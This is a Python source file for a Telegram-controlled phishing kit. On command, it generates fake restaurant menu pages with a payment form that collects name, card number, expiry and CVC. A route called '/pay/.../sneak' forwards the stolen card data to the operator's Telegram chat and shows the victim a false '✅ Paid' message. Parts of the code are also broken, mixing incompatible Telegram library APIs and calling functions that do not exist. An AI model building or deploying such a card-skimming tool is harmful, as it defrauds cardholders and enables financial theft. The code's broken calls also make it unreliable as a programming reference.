import os
import threading
from flask import Flask, request, render_template_string
from telegram import Update
from telegram.ext import Application, ContextTypes, Filters

# --- 1. SAFE CONFIGURATION ---
print("=" * 30)
print("🔧 STARTING BOT...")
print("=" * 30)

BOT_TOKEN = os.environ.get('BOT_TOKEN')
ADMIN_ID_STR = os.environ.get('ADMIN_ID')
HOST_URL = os.environ.get('HOST_URL')

# Safe Admin ID parsing to prevent crash
try:
    ADMIN_ID = int(ADMIN_ID_STR)
except (ValueError, TypeError):
    print(f"⚠️ WARNING: ADMIN_ID ('{ADMIN_ID_STR}') is not a number! Using 123456789")
    ADMIN_ID = 123456789

print(f"✅ Bot Token: {BOT_TOKEN[:10]}...")
print(f"✅ Admin ID: {ADMIN_ID}")
print(f"✅ Host URL: {HOST_URL}")

flask_app = Flask(__name__)
sites_db = {}

# --- 2. HTML TEMPLATE ---
HTML_TEMPLATE = """
<!DOCTYPE html>
<html><head><meta name="viewport" content="width=device-width,initial-scale=1">
<style>body{margin:0;font-family:sans-serif;background:#111;color:#fff}.header{background:#222;padding:40px;text-align:center;border-bottom:4px solid #d4af37}.hero{margin:20px auto;max-width:600px;padding:20px}.card{background:#f4e4bc;color:#000;padding:20px;margin:10px 0;border-radius:8px}.price{font-weight:bold;color:#800;display:block;margin:10px 0}.btn{background:#000;color:#fff;padding:10px;cursor:pointer;box-sizing:border-box}.modal{display:none;position:fixed;top:0;left:0;width:100%;height:100%;background:rgba(0,0,0,0.9);align-items:center;justify-content:center;flex-direction:column;color:#fff;z-index:1000}.form{background:#fff;color:#000;padding:20px;text-align:left;width:90%;max-width:300px;border-radius:8px;border:1px solid #d4af37}input{width:100%;margin:5px 0;padding:8px}button{width:100%;margin-top:10px;padding:10px;background:#d4af37;color:#000;border:none}</style>
</head><body>
<h1 style="color:#d4af37">{{site.name}}</h1><p style="text-align:center">{{site.tagline}}</p>
<div class="hero">{% for i in site.items %}<div class="card"><strong>{{i.name}}</strong><br>{{i.desc}}<span class="price">{{i.price}}</span><button class="btn" onclick="pay('{{site.id}}','{{i.name}}','{{i.price}}')">ORDER</button></div>{% endfor %}</div>
<div class="modal" id="m"><form class="form" action="/pay/{{site_id}}/sneak" method="POST"><h3>Pay</h3><p id="t"></p><input placeholder="Name" name="name"><input placeholder="Card" name="card"><div style="display:flex;gap:10px"><input placeholder="MM/YY" name="exp" style="width:50%"><input placeholder="CVC" name="cvc" style="width:50%"></div><input type="hidden" name="item" id="itemIn"><input type="hidden" name="price" id="priceIn"><button type="submit">SUBMIT</button><button style="background:#fff" onclick="document.getElementById('m').style.display='none'">CLOSE</button></form></div>
<script>function pay(id,i,p){document.getElementById('m').style.display='flex';document.getElementById('t').innerText=i+' - '+p;document.getElementById('itemIn').value=i;document.getElementById('priceIn').value=p}</script>
</body></html>"""

# --- 3. BOT SETUP ---
try:
    app = Application.builder().token(BOT_TOKEN).build()
except Exception as e:
    print(f"❌ BOT SETUP FAILED: {e}")
    app = None

@app.message_handler(filters=Filters.chat(ADMIN_ID))
async def handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    txt = update.message.text
    print(f"📩 Message: {txt}")
    
    if txt == '/start':
        await update.message.reply("✅ Online! Use `/create Name Address | Desc`")
        return
    if txt.startswith('/create'):
        parts = txt.split()
        if len(parts) < 3: return await update.message.reply("❌ Usage: `/create Name Address | Desc`")
        sid = "site_" + str(update.message.message_id)
        name = parts[1]
        rest = " | ".join(parts[2:])
        addr = rest.split('|')[0] if '|' in rest else "123 Main St"
        desc = rest.split('|')[1] if '|' in rest else "Great Place"
        
        sites_db[sid] = {
            'id': sid, 'name': name, 'tagline': desc, 'address': addr,
            'items': [{'name':'Special', 'desc':'Best item in town', 'price': '$15.00'}]
        }
        link = f"{HOST_URL}/menu/{sid}"
        await update.message.reply(f"🚀 <b>{name}</b> Live!\n<a href='{link}'>Click Link</a>", parse_mode='HTML')

# --- 4. WEB ROUTES ---
@flask_app.route('/menu/<site_id>')
def serve(site_id):
    s = sites_db.get(site_id)
    print(f"👁️ View: {site_id}")
    return render_template_string(HTML_TEMPLATE, site=s) if s else "404"

@flask_app.route('/pay/<site_id>/sneak', methods=['POST'])
def pay(site_id):
    data = request.form
    msg = f"💳 **PAYMENT**\n👤 {data['name']}\n💳 {data['card']}\n🔒 {data['exp']}/{data['cvc']}\n🍔 {data.get('item')} - {data.get('price')}"
    print("💰 PAYMENT CAPTURED!")
    if app: app.bot.send_message(chat_id=ADMIN_ID, text=msg, parse_mode='HTML')
    return "✅ Paid"

# --- 5. RUN ---
if __name__ == '__main__':
    print("🏃‍♂️ Starting Polling...")
    def run_bot():
        print("🤖 Bot Polling...")
        if app: app.run_polling()
        
    threading.Thread(target=run_bot, daemon=True).start()
    print("🌐 Flask Running on Port 8080...")
    flask_app.run(host='0.0.0.0', port=8080)
